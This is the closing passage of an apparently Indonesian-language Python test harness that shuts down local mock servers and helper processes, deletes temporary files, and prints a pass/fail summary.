                  f"exit={rc12b} gf=[{gf_cves12b}] err={err12b.strip()[:80]}")
    finally:
        for srv in (site, proxy, proxy2, php_srv, shell_srv, waf_srv):
            try:
                srv.shutdown()
                srv.server_close()
            except Exception:
                pass
        if php_srv_proc is not None:
            try:
                php_srv_proc.terminate()
                php_srv_proc.wait(timeout=5)
            except Exception:
                try:
                    php_srv_proc.kill()
                except Exception:
                    pass
        if gf_proc is not None:
            try:
                gf_proc.terminate()
                gf_proc.wait(timeout=5)
            except Exception:
                try:
                    gf_proc.kill()
                except Exception:
                    pass
        for sfp in state_file_cleanup:
            try:
                os.remove(sfp)
            except OSError:
                pass
        shutil.rmtree(swarm_tmp, ignore_errors=True)
        shutil.rmtree(post_tmp, ignore_errors=True)
        shutil.rmtree(gf_tmp, ignore_errors=True)

    passed = sum(1 for _, ok, _ in RESULTS if ok)
    failed = len(RESULTS) - passed
    print("=" * 72)
    print(f"HASIL: {passed}/{len(RESULTS)} PASS, {failed} FAIL")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
